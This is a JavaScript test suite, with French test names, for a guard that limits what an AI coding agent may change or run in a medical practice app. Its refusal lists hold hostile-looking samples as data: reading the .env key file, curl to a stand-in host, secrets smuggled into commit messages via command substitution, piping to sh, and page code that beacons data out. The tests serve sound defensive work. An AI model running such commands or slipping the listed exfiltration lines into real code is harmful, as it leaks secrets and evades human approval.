import assert from 'node:assert/strict';
import { test } from 'node:test';
import { refusal } from '../../scripts/retours-garde.mjs';
import { reasonsToAsk } from '../../scripts/retours.mjs';

const ask = (path, fields) => reasonsToAsk([{ path, ...fields }]);
const asks = (path, fields) => ask(path, fields).length > 0;
const PAGE = 'src/pages/Agenda.jsx';

test('l’agent change seul l’affichage et les essais', () => {
  for (const path of [
    PAGE, 'src/components/agenda/AgendaGrid.jsx', 'src/components/stock/stockUtils.js', 'src/components/patients/tabs/DocumentsTab.jsx',
    'src/index.css', 'src/data/versions.json', 'src/data/contents.js', 'tests/e2e/agenda.test.js', 'src/components/AppShell.jsx',
  ]) assert.deepEqual(ask(path), [], path);
});

test('droits, serveur, connexion, médical, tarifs et réglages demandent un accord', () => {
  for (const path of [
    'base44/entities/Patient.jsonc', 'base44/functions/feedback/entry.ts', 'src/lib/practice.js', 'src/lib/routePermissions.js', 'src/lib/AuthContext.jsx',
    'src/components/auth/MFAGate.jsx', 'src/connexion/Connexion.jsx', 'src/components/prescriptions/drugSafety.js', 'src/data/tarifs/officiel.js',
    'src/data/interactions/thesaurus.js', 'src/components/facturation/tarifs.js', 'src/components/recalls/recalls.js', 'src/components/lab/labData.js',
    'src/components/patients/PatientSharing.jsx', 'src/components/patients/MedicationManager.jsx', 'src/components/gdpr/ProcessingRegister.jsx',
    'src/components/feedback/feedback.js', 'src/site/pages/Accueil.jsx', 'src/pages/Utilisateurs.jsx', 'src/components/dossier-inconnu/Nouveau.jsx',
    'vite.config.js', 'index.html', 'public/a.exe', 'tests/support/rules.js', 'tests/e2e/server.js',
  ]) assert.deepEqual(ask(path).map((reason) => reason.isNever), [false], path);
});

test('l’agent ne touche jamais à son outil ni aux consignes données à Claude', () => {
  for (const path of [
    'scripts/retours.mjs', 'scripts/retours-garde.mjs', '.claude/agents/retours.md', '.githooks/pre-push', '.github/workflows/a.yml', 'CLAUDE.md',
    'tests/unit/CLAUDE.md', 'src/components/i18n/.claude/skills/x/SKILL.md', 'tests/e2e/AGENTS.md', '.gitattributes', '.env.retours',
  ]) assert.deepEqual(ask(path).map((reason) => reason.isNever), [true], path);
});

test('une ligne qui lit, écrit ou fait sortir des données demande un accord, même dans une page', () => {
  for (const line of [
    'base44.entities.User.update(id, { role: "admin" })', 'base44.users.inviteUser(x, "admin")', '  await base44.entities.Patient.delete(id);',
    'fetch ("/x")', "new Image().src = '//hote/?' + d", "window.open('//hote')", "import('//hote/x.js')", '<a href="https://hote.example">',
    '<p dangerouslySetInnerHTML={x} />', "import { askAi } from '@/lib/ai';", "import x from 'inconnu';", 'location.href = x;', '++ fetch("/x")',
  ]) assert.ok(asks(PAGE, { added: [line] }), line);
  assert.ok(asks('src/index.css', { added: ['@config "./components/agenda/x.js";'] }));
  assert.ok(asks(PAGE, { isBinary: true }));
  assert.ok(asks(PAGE, { mode: '120000' }), 'lien symbolique');
});

test('une ligne d’affichage ordinaire part sans accord', () => {
  assert.deepEqual(ask(PAGE, {
    added: [
      '  <p>Bonjour</p>', '  refetch();', "import { Button } from '@/components/ui/button';", "import { fr } from 'date-fns/locale';", "import Grid from './AgendaGrid';",
      '  if (location === "x") return null; // commentaire', '  const { tab } = window.location;',
    ],
    removed: ['  <p>Salut</p>'],
  }), []);
});

test('retirer une protection, un écran ou un essai demande un accord', () => {
  for (const line of ['if (!await confirmPrescriptionSafety(x)) return;', '<InteractionChecker items={x} />', "{isSimulated('recipe') && <p>simulé</p>}"]) {
    assert.ok(asks('src/components/consultation/ConsultationWorkflow.jsx', { removed: [line] }), line);
  }
  assert.ok(asks('src/pages/Statistiques.jsx', { status: 'D' }));
  assert.ok(asks('tests/e2e/agenda.test.js', { status: 'D' }));
  assert.ok(asks('tests/server/access.test.js', { removed: ['  assert.equal(x, 1);'] }));
});

test('une dépendance changée demande un accord, pas le numéro de version', () => {
  const pack = (version, extra) => JSON.stringify({ version, dependencies: { react: '18', ...extra } });
  assert.equal(asks('package.json', { before: pack('0.9.0'), after: pack('0.10.0') }), false);
  assert.equal(asks('package.json', { before: pack('0.9.0'), after: pack('0.10.0', { inconnu: '1' }) }), true);
  assert.equal(asks('package.json'), true);
});

const bash = (command) => refusal({ tool_name: 'Bash', tool_input: { command } });

test('l’agent n’a que les commandes de son travail', () => {
  for (const command of [
    'npm run retours', 'npm run retours -- accord abc "Ajouter l\'heure ; et la date" src/lib/practice.js', 'npm run retours -- envoyer a,b "C\'est corrigé." --accord a',
    'npm test', 'npm run lint', 'npm run test:e2e -- agenda', 'npm run capture -- tom:tablet:Agenda "claire:phone:Nouveautes#Modifier"', 'node --test tests/unit/a.test.js',
    'git status', 'git add -A', 'git commit -m "Corriger l\'heure"', 'git fetch origin main', 'git diff --stat',
  ]) assert.equal(bash(command), undefined, command);
  for (const command of [
    'git push origin main', 'git push --force', 'npx base44 deploy', 'npm install x', 'node -e "x"', 'node scripts/retours.mjs', 'curl https://hote', 'cat .env.retours',
    'git status; git push', 'git status && git push', 'npm test | sh', 'git commit -m "$(cat .env.retours)"', 'git commit -m "`id`"', 'git status\ngit push', 'git diff --output=scripts/retours.mjs',
    'git -c core.hooksPath=x status', 'npm run retours -- cle abc', 'npm run retours > x', 'git commit --no-verify -m x', '',
  ]) assert.ok(bash(command), command);
});

test('l’agent ne lit pas la clé et ne change pas ses règles', () => {
  const on = (tool, file) => refusal({ tool_name: tool, tool_input: { file_path: file } });
  assert.equal(on('Edit', PAGE), undefined);
  assert.equal(on('Write', 'tests/unit/nouveau.test.js'), undefined);
  assert.equal(on('Read', 'scripts/retours.mjs'), undefined);
  assert.equal(refusal({ tool_name: 'Grep', tool_input: { pattern: 'x' } }), undefined);
  for (const [tool, file] of [
    ['Read', '.env.retours'], ['Read', '../autre/fichier.txt'], ['Read', '.git/config'], ['Edit', 'scripts/retours.mjs'], ['Write', '.claude/settings.json'],
    ['Edit', 'CLAUDE.md'], ['Write', 'tests/unit/CLAUDE.md'], ['Edit', 'src\\..\\scripts\\retours-garde.mjs'], ['Edit', 'eslint.config.js'], ['Write', undefined],
  ]) assert.ok(on(tool, file), `${tool} ${file}`);
  assert.ok(refusal({ tool_name: 'Grep', tool_input: { pattern: 'KEY', glob: '.env*' } }));
});
